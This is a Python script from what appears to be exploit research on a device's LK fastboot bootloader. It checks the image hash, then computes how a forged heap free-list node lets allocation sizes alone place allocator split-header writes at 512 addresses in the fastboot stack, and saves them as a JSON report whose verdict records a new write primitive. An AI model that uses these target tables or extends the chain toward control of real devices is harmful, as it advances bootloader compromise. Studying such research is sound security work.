#!/usr/bin/env python3
"""Verify allocator split-header targets reachable from the RCP-16 forged node."""

from __future__ import annotations

import hashlib
import json
from pathlib import Path

ROOT = Path(__file__).resolve().parent
LK = Path("../rea-analysis/lidar2022-lk-payload.bin")
OUT = ROOT / "generated" / "lidar-forged-node-stack-metadata-targets.json"

LK_SHA256 = "6d71f9b522bf2954f3a57137c9f5e0a8fad081dd3e618ee36b280d820cb13e01"
BASE = 0x41E00000

# RCP-16 exact state after ten persistent 0x8c sparse scratch leaks and the
# wrapped 0x0c metadata operation.
FORGED_START = 0x41E51560
FORGED_SIZE = 0x4845415C
ALIGNMENT = 0x40
ALLOC_OVERHEAD_WITH_ALIGNMENT = 0x4C
RETURN_DELTA = 0x20
FREE_SENTINEL = 0x41E3C7A8

FASTBOOT_STACK_LO = 0x41E5F1EC
FASTBOOT_STACK_HI = 0x41E671EC


def sha256(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as f:
        for block in iter(lambda: f.read(1024 * 1024), b""):
            h.update(block)
    return h.hexdigest()


def align_up(value: int, alignment: int) -> int:
    return (value + alignment - 1) & ~(alignment - 1)


def main() -> None:
    assert sha256(LK) == LK_SHA256

    # The aligned sparse scratch pointer for this forged-node residue is fixed.
    scratch_return = align_up(FORGED_START + 0x0C, ALIGNMENT)
    assert scratch_return == FORGED_START + RETURN_DELTA == 0x41E51580

    # For every ordinary, non-wrapping block size B, Q=align64(B), the
    # allocator backing extent is N=Q+0x4c, and the largest finite FILL is at
    # most Q bytes. Therefore a FILL stops at least 0x2c before the split node.
    representative_blocks = [1, 4, 0x3F, 0x40, 0x41, 0x1000, 0xDC40]
    fill_bounds = []
    for block_size in representative_blocks:
        q = align_up(block_size, ALIGNMENT)
        n = q + ALLOC_OVERHEAD_WITH_ALIGNMENT
        trailing = FORGED_START + n
        fill_extent = block_size & ~3
        gap = trailing - (scratch_return + fill_extent)
        assert q >= fill_extent
        assert gap >= 0x2C
        fill_bounds.append(
            {
                "block_size": hex(block_size),
                "aligned_request": hex(q),
                "backing_extent": hex(n),
                "trailing_free_node": hex(trailing),
                "fill_extent": hex(fill_extent),
                "gap_before_trailing_header": hex(gap),
            }
        )

    # A split header can nevertheless be positioned by allocation size alone.
    # T=S+Q+0x4c, so every reachable T has residue 0x2c modulo 0x40.
    assert (FORGED_START + ALLOC_OVERHEAD_WITH_ALIGNMENT) % ALIGNMENT == 0x2C
    targets = []
    target = FASTBOOT_STACK_LO
    assert target % ALIGNMENT == 0x2C
    while target + 0x0C <= FASTBOOT_STACK_HI:
        q = target - FORGED_START - ALLOC_OVERHEAD_WITH_ALIGNMENT
        n = q + ALLOC_OVERHEAD_WITH_ALIGNMENT
        remaining = FORGED_SIZE - n
        assert q > 0 and q % ALIGNMENT == 0
        assert n == target - FORGED_START
        assert FORGED_SIZE > n + 0x0C  # exact allocator split condition
        assert remaining >= 0x0C
        targets.append(
            {
                "header": hex(target),
                "sparse_block_size": hex(q),
                "allocator_backing_extent": hex(n),
                "words_written": [
                    hex(FREE_SENTINEL),
                    hex(FREE_SENTINEL),
                    hex(remaining),
                ],
            }
        )
        target += ALIGNMENT

    assert len(targets) == 0x200
    assert targets[0]["header"] == "0x41e5f1ec"
    assert targets[0]["sparse_block_size"] == "0xdc40"
    assert targets[-1]["header"] == "0x41e671ac"

    # The first two words are an even data pointer and the third is a derived
    # remaining-size value. This establishes an allocator metadata write into
    # the stack, not an executable PC value or a consumed control slot.
    executable_lo, executable_hi = 0x41E00000, 0x41E4706C
    direct_thumb_values = []
    for row in targets:
        for value_s in row["words_written"]:
            value = int(value_s, 16)
            if executable_lo <= (value & ~1) < executable_hi and value & 1:
                direct_thumb_values.append(value_s)
    assert direct_thumb_values == []

    report = {
        "evidence_class": "SHIPPED_LK_HASH_PLUS_EXACT_ALLOCATOR_ARITHMETIC",
        "lk_sha256": LK_SHA256,
        "input_state": {
            "source_checkpoint": "RCP-16",
            "forged_free_node": [hex(FORGED_START), hex(FORGED_START + FORGED_SIZE)],
            "forged_size": hex(FORGED_SIZE),
            "alignment": hex(ALIGNMENT),
            "free_list_sentinel": hex(FREE_SENTINEL),
        },
        "normal_fill_bound": {
            "formula": "gap = 0x2c + align64(B) - (B & ~3)",
            "minimum_gap": "0x2c",
            "trailing_header_corruptible_by_its_own_finite_fill": False,
            "representatives": fill_bounds,
        },
        "allocation_only_stack_retarget": {
            "formula": "T = forged_start + align64(B) + 0x4c",
            "stack": [hex(FASTBOOT_STACK_LO), hex(FASTBOOT_STACK_HI)],
            "target_residue_mod_0x40": "0x2c",
            "target_count": len(targets),
            "first_target": targets[0],
            "last_target": targets[-1],
            "all_targets": targets,
            "requires_fill_to_write_header": False,
            "requires_lower_block_write": False,
        },
        "verdict": {
            "new_alternate_write_primitive_found": True,
            "direct_finite_stack_paint_required": False,
            "allocator_split_metadata_can_reach_fastboot_stack": True,
            "normal_fill_can_corrupt_own_trailing_node": False,
            "direct_executable_thumb_value_written": False,
            "exact_live_control_slot_consumption_proved": False,
            "control_transfer_proved": False,
            "physical_execution_proved": False,
            "device_probe_justified": False,
            "next_question": "Map the 0x2c-mod-0x40 split headers against exact live sparse/allocator frame slots and test whether a later unlink/coalesce consumes any overwritten stack word as control data.",
        },
    }

    OUT.parent.mkdir(parents=True, exist_ok=True)
    OUT.write_text(json.dumps(report, indent=2) + "\n")
    print("LIDAR_FORGED_NODE_STACK_METADATA_TARGETS_PASS")
    print(json.dumps(report["verdict"], sort_keys=True))


if __name__ == "__main__":
    main()
